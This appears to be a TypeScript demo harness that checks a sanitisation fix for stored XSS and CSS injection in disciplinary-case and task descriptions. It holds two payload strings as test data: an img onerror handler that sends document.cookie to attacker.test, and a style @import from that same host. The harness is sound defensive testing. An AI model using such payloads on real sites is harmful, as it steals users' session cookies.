/**
 * Stored XSS / CSS-injection lab demo: disciplinary case description + task
 * description (backend/src/modules/disciplinary/disciplinary.controller.ts,
 * backend/src/modules/tasks/tasks.controller.ts).
 *
 * Phase A reproduces the pre-fix vulnerable code path byte-for-byte (no
 * sanitization before `prisma.disciplinaryCase.create` / `prisma.task.create`).
 * Phase B exercises the CURRENT source's `sanitizePlainText` against the same
 * payloads to prove the fix neutralizes them.
 *
 * No live Postgres instance is required — Postgres does not HTML-escape TEXT
 * columns, so whatever string is handed to Prisma's `create()` is exactly
 * what is persisted and later returned by the API; this harness reproduces
 * that hand-off using the real crypto/sanitize libs.
 *
 * Run: npx tsx scripts/xss_css_injection_demo.ts
 */
import fs from "fs";
import path from "path";

async function main() {
  const { encryptField, decryptField } = await import("../src/lib/crypto");
  const { sanitizePlainText } = await import("../src/lib/sanitize");

  const scriptPayload =
    'Repeated lateness in Q2. <img src=x onerror="fetch(\'https://attacker.test/steal?c=\'+encodeURIComponent(document.cookie))"> Manager notified.';
  const cssExfilPayload =
    "Missed deadline on the Q2 report. <style>@import url('https://attacker.test/steal.css');</style> Escalated to HR.";

  // --- Phase A: vulnerable (pre-fix) code path ------------------------------
  // Exact pre-fix line: `description: encryptField(description)` — no sanitizePlainText.
  const discCipherBefore = encryptField(scriptPayload);
  const discReturnedBefore = decryptField(discCipherBefore);

  // Exact pre-fix line: `description,` — identity passthrough into Task.create.
  const taskReturnedBefore = cssExfilPayload;

  const A_vulnerable = {
    disciplinary_payload: scriptPayload,
    disciplinary_stored_and_returned: discReturnedBefore,
    disciplinary_payload_survived_intact: discReturnedBefore === scriptPayload,
    task_payload: cssExfilPayload,
    task_stored_and_returned: taskReturnedBefore,
    task_payload_survived_intact: taskReturnedBefore === cssExfilPayload,
  };

  // --- Phase B: hardened (current, fixed) code path -------------------------
  // Current line: `description: encryptField(sanitizePlainText(description))`.
  const sanitizedDiscInput = sanitizePlainText(scriptPayload);
  const discCipherAfter = encryptField(sanitizedDiscInput);
  const discReturnedAfter = decryptField(discCipherAfter);

  // Current line: `description: description ? sanitizePlainText(description) : undefined`.
  const taskReturnedAfter = sanitizePlainText(cssExfilPayload);

  const B_hardened = {
    disciplinary_sanitized_input: sanitizedDiscInput,
    disciplinary_stored_and_returned: discReturnedAfter,
    disciplinary_tags_stripped: !/[<>]/.test(discReturnedAfter),
    task_sanitized_and_returned: taskReturnedAfter,
    task_tags_stripped: !/[<>]/.test(taskReturnedAfter),
    task_css_import_removed: !taskReturnedAfter.includes("@import") && !taskReturnedAfter.includes("attacker.test"),
  };

  const out = {
    generated_at: new Date().toISOString(),
    phases: { A_vulnerable, B_hardened },
    pass:
      A_vulnerable.disciplinary_payload_survived_intact &&
      A_vulnerable.task_payload_survived_intact &&
      B_hardened.disciplinary_tags_stripped &&
      B_hardened.task_tags_stripped &&
      B_hardened.task_css_import_removed,
  };

  fs.writeFileSync(path.join(__dirname, "xss_css_injection_demo_evidence.json"), JSON.stringify(out, null, 2));
  console.log(JSON.stringify(out, null, 2));
  console.log(out.pass ? "PASS" : "FAIL");
  process.exit(out.pass ? 0 : 1);
}

main().catch((err) => {
  console.error("Demo harness failed:", err);
  process.exit(1);
});
